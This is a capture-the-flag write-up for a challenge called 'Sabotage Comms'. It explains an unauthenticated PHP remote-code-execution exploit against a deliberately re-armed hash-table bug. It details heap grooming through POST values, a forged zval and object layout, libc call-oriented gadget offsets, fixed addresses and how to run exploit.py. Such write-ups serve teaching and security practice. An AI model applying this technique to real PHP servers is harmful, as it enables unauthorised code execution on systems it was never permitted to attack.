# Sabotage Comms - writeup

Unauthenticated PHP RCE via a re-armed **CVE-2026-109618** (the HashTable
"bailout" half-insert). Everything happens over HTTP on port 8080; there is **no
application bug**. `exploit.py` in this folder is a tuned one-shot for the
shipped build.

The whole thing breaks into five questions, answered in order below:

1. What are you given, and where is the bug?
2. Why does a half-finished hash insert hand you a fake zval?
3. How do you make that fake zval point at memory you control?
4. How do you turn "one controlled object destructor" into `system()`?
5. Where do the four fixed addresses come from, and how do you fire it?

---

## 1. Recon — what you get and where the bug is

The handout is the exact artefacts the instance runs:

```
php            the PHP CLI the server runs (php -S), non-PIE, not stripped, with debug_info
libc.so.6      the libc that php is dynamically linked against
Dockerfile     builds the runtime image; header says php-src commit 31c0ea7...
docker-compose.yml, entrypoint.sh, php/php.ini, www/index.php
```

Two facts from the environment do all the heavy lifting later, so note them now:

- **`entrypoint.sh` runs `setarch -R` and the binary is non-PIE** (`file php` →
  `ELF ... executable`, not `pie executable`). Non-PIE fixes the program's own
  addresses; `setarch -R` (`personality(ADDR_NO_RANDOMIZE)`) switches ASLR off,
  which fixes the libc base and the heap too. **Every address is constant**, so
  you read them once and hard-code them.
- **`php.ini` sets `auto_globals_jit = Off`.** With JIT off, `$_POST` (and the
  other superglobals) are built during *request startup* — before `index.php`
  runs. So a bare `POST /` reaches PHP's request parser pre-auth; you never need
  anything from the app.

**Finding the bug.** The Dockerfile header says php was built from commit
`31c0ea7` — "Avoid state corruption via bailout", the upstream **fix** for
CVE-2026-109618. So the vuln class is known; the question is what was changed on
top of the fix. The binary is not stripped, so diff it against a clean build of
the same commit, or just reverse `_zend_hash_add_or_update_i` and read strings.
You will find a sentinel check that does not belong in upstream:

```
if (ZSTR_LEN(key) == 8 && memcmp(ZSTR_VAL(key), "__vent__", 8) == 0) {
    /* skip ZVAL_COPY_VALUE: leave p->val uninitialised */
}
```

That is the whole re-arm: for a key named **`__vent__`**, the insert does
everything *except* write the bucket's value.

---

## 2. The primitive — a counted bucket with an uninitialised value

`_zend_hash_add_or_update_i()` (Zend/zend_hash.c) adds a bucket roughly like
this:

```c
idx = ht->nNumUsed++;             /* the bucket is now COUNTED ...          */
ht->nNumOfElements++;
p = ht->arData + idx;
p->key = key; p->h = h;           /* ... keyed and linked into the chain ...*/
/* ZVAL_COPY_VALUE(&p->val, pData);  <- for "__vent__" this is SKIPPED      */
```

Normally the last line copies the value in. Skipped, the table keeps a bucket
that is **counted, keyed and linked, but whose `val` is whatever 16 bytes were
already sitting in `arData[idx]`** — stale heap. (This is exactly the state the
real CVE produced when an OOM `longjmp` aborted the insert mid-way; here a
sentinel key produces it deterministically, so the challenge is pure
exploitation, not winning an allocation race.)

Nothing is wrong yet — until the request ends. At shutdown PHP destroys
`$_POST` and all its sub-arrays. The destructor walks **every counted bucket**
and treats each `val` as a live zval:

```
i_zval_ptr_dtor(&p->val)
  -> type is IS_OBJECT && refcounted
     -> GC_DELREF(obj) == 0
        -> obj->handlers->dtor_obj(obj)   /  free_obj(obj)
```

So if we can make the stale 16 bytes *look like* a refcounted `IS_OBJECT` zval
whose `obj` pointer we choose, shutdown will call
`obj->handlers->dtor_obj(obj)` on an object **we built**. That is the pivot from
"uninitialised memory" to "controlled indirect call".

**Triggering it:** the key only has to be inserted into *some* array via this
path. A nested POST key does it — `a[__vent__]=x` makes PHP create sub-array `a`
and insert the key `__vent__` into it. To get the sentinel to land on a
*predictable* slot, send three keys:

```
a[k0]=...&a[k1]=...&a[__vent__]=...
```

`a` grows into a 4-slot packed→mixed table; its `arData` is a fresh **160-byte**
allocation and `__vent__` lands at `arData[2]`, i.e. **chunk offset 0x60**.

---

## 3. Controlling the stale bytes — heap grooming

The stale `val` is "whatever was in that 160-byte chunk before". So we must make
sure that chunk previously held **our** bytes. zend_mm (PHP's allocator) serves
same-size requests from a per-size-class freelist, LIFO. If we fill the
bin-160 freelist with chunks whose contents we control, then `a`'s `arData`
reuses one and the sentinel slot reads back our data.

A POST **value** of length 128 is itself allocated as a bin-160 `zend_string`
(header + len + NUL rounds 128 up into the 160 class). Its character data starts
at chunk offset **0x18**, so chunk offset `0x60` corresponds to **byte
`0x60 - 0x18 = 0x48 = 72`** of the value. So:

- Send several requests, each with hundreds of 128-byte values, to seed the
  bin-160 freelist (`PRIME_REQS` × `PRIME_FIELDS` in the script).
- In each value, place a fake `IS_OBJECT` zval at offset 72:

  ```
  value[72:80] = BUF_ADDR        # zval.value.obj  -> our forged object
  value[80:84] = 0x108           # zval.u1.type_info = IS_OBJECT | (IS_TYPE_REFCOUNTED<<8)
  ```

  The refcounted flag (`0x1xx`) is mandatory — without it `i_zval_ptr_dtor`
  treats the zval as a plain scalar and never calls the destructor. Fill the
  rest of the value with `\0` so the *other* superglobals' `__vent__` sentinels
  (e.g. `$_REQUEST`) read a harmless `IS_UNDEF` and don't crash before our one
  fires.

Now the sentinel bucket's stale `val` is a refcounted `IS_OBJECT` whose `obj`
points at `BUF_ADDR` — a location we are about to fill.

---

## 4. From a controlled destructor to `system()`

`BUF_ADDR` must hold a forged `zend_object` that survives until shutdown. We
spray many copies of it **as POST values in the same trigger request**, so one
reliably lands at the fixed address `BUF_ADDR` and is still alive when `a` is
destroyed.

The destructor path reads `obj`, then `obj->handlers` (at `obj+0x18`), then
calls `handlers->dtor_obj(obj)` with `obj` in both `rax` and `rdi`. We want this
to end in `system("cp /flag.txt /app/www/pwn.txt")`. This minimal php build has
no convenient `system`-gadget, so we chain two small call-oriented gadgets found
in the handout libc:

```
+0x000  gc: refcount=1, type_info=IS_OBJECT     # GC_DELREF -> 0 -> dtor fires
+0x008  &cmd  (= BUF_ADDR+0x40)                  # COP loads rdi from [obj+8]
+0x018  handlers (= BUF_ADDR+0x100)
+0x020  SYSTEM                                   # final call target (via TRAMP)
+0x040  "cp /flag.txt /app/www/pwn.txt; chmod 644 ..."   # the command string (rdi)
+0x108  free_obj = COP
+0x110  dtor_obj = COP
+0x328  TRAMP
```

- **COP** = `mov 0x8(%rdi),%rdi ; push ... ; call *0x328(%rax)`. On entry
  `rdi = rax = obj`, so this sets `rdi = [obj+8] = &cmd` and then calls
  `[obj+0x328]`.
- **TRAMP** = `call *0x20(%rax)`. One extra `call`, which pushes 8 bytes and so
  **re-aligns the stack to 16 bytes** before finally calling `[obj+0x20] =
  system`. This matters: glibc's `system`/`do_system` uses aligned-move
  instructions and **faults if entered with `rsp % 16 == 0`** (i.e. mis-aligned
  for the ABI). The trampoline is purely there to fix alignment; drop it and you
  get a crash inside libc *before* the command ever runs.

Net effect: `system(&cmd)` with `rdi` pointing at our command and a correctly
aligned stack → the command runs as the unprivileged `comms` user.

---

## 5. Addresses, firing, loot

Because the build is non-PIE and ASLR is off, the four values are constant.
Recover them **once** from the handout:

```bash
docker compose up --build -d
CID=$(docker compose ps -q app)
docker exec -it "$CID" bash -c 'apt-get update && apt-get install -y gdb procps'
docker exec -it "$CID" gdb -p "$(docker exec "$CID" pgrep -f 'php -S')"
(gdb) p (void*)system                 # -> SYSTEM   (also fixes LIBC_BASE)
# COD/TRAMP: ropper/objdump the handout libc for the two gadgets:
#   COP  : mov 0x8(%rdi),%rdi ; ... ; call *0x328(%rax)
#   TRAMP: call *0x20(%rax)
# BUF_ADDR: break php_request_shutdown, then in the trigger request
#   find /g <heap_lo>,<heap_hi>, 0x0000010800000001   (the forged gc word);
#   the first 0x..018-aligned hit is the first live sprayed object.
```

The reference build's values are already filled into `exploit.py`:

```
SYSTEM   = 0x7ffff7d28490
COP      = 0x7ffff7e2b6c0      # libc + 0x14f6c0
TRAMP    = 0x7ffff7e16aed      # libc + 0x13aaed
BUF_ADDR = 0x7ffff7a71018
```

The flag lives at `/flag.txt` (mode 0444, **outside** the docroot). `php -S`
won't serve a path outside `-t /app/www`, and the console has no file-read
primitive, so code execution is the only way to read it — no privesc needed, the
`comms` worker can already read a 0444 file once you run code as it. The command
copies the flag into the docroot; the supervisor restarts the worker the hijack
crashed; the script then fetches `/pwn.txt`:

```bash
python3 exploit.py http://TARGET:8080
# [*] priming heap + firing sentinel on http://TARGET:8080
# [*] waiting for supervisor restart, fetching staged flag...
# [+] FLAG: zeroday{...}
```

Against an instance you reach over HTTPS, point the script at that URL instead;
the protocol is identical.

### Why it is a reliable one-shot

Non-PIE + ASLR-off pin the code, libc and heap; the groom makes the sentinel
slot deterministic; the spray guarantees a live object at `BUF_ADDR`; and the
alignment trampoline keeps `system` from faulting. The same request sequence
reproduces the same heap every time, so the exploit works on a fresh worker and
after recon traffic alike.
